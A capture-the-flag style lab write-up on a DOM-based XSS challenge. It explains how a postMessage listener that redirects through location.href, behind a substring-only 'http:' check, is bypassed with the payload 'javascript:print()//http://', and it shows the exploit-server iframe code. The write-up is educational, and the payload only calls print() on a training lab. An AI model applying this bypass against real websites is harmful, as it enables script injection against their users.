# Lab 2 — DOM-based: DOM XSS using web messages and a JavaScript URL

**Level:** Practitioner | **Status:** Solved

## The setup

Goal: use the exploit server to construct a page that posts a message exploiting this vulnerability and calls `print()`. Different vulnerability shape from Lab 1 — this one's a DOM-based **redirect**, not an `innerHTML` injection.

Listener (homepage again):

```js
window.addEventListener('message', function(e) {
    var url = e.data;
    if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
        location.href = url;
    }
}, false);
```

## Why it worked

- Same missing-origin-check flaw as Lab 1.
- The sink is **`location.href`** — a redirect sink.
- The "filter" — `url.indexOf('http:') > -1 || url.indexOf('https:') > -1` — only checks that the substring `http:`/`https:` appears **somewhere** in the string. It does not check the URL actually starts with it, or is well-formed.

## Payload

```
javascript:print()//http://
```

`location.href` accepts `javascript:` URIs, which execute as code instead of navigating. The string contains the literal substring `http:` (satisfying the filter), but `//` starts a JS line-comment that neutralizes the trailing `http://` so it's never treated as a real destination.

## Exploit server body

```html
<iframe src="https://YOUR-LAB-ID.web-security-academy.net/" onload="exploit()"></iframe>

<script>
    function exploit() {
        var iframe = document.querySelector('iframe');
        iframe.contentWindow.postMessage('javascript:print()//http://', '*');
    }
</script>
```

## General lesson

A client-side "validation" check built on `indexOf`/`includes` is a **substring-presence check**, not a format or position check. Always ask whether the required substring could be smuggled in somewhere harmless — after a comment delimiter, inside a fragment, as part of an unused parameter — rather than appearing where the developer assumed it would.

---

[← Lab 1](./lab-01.md) · [All DOM-based labs](./README.md) · [Lab 3 →](./lab-03.md)
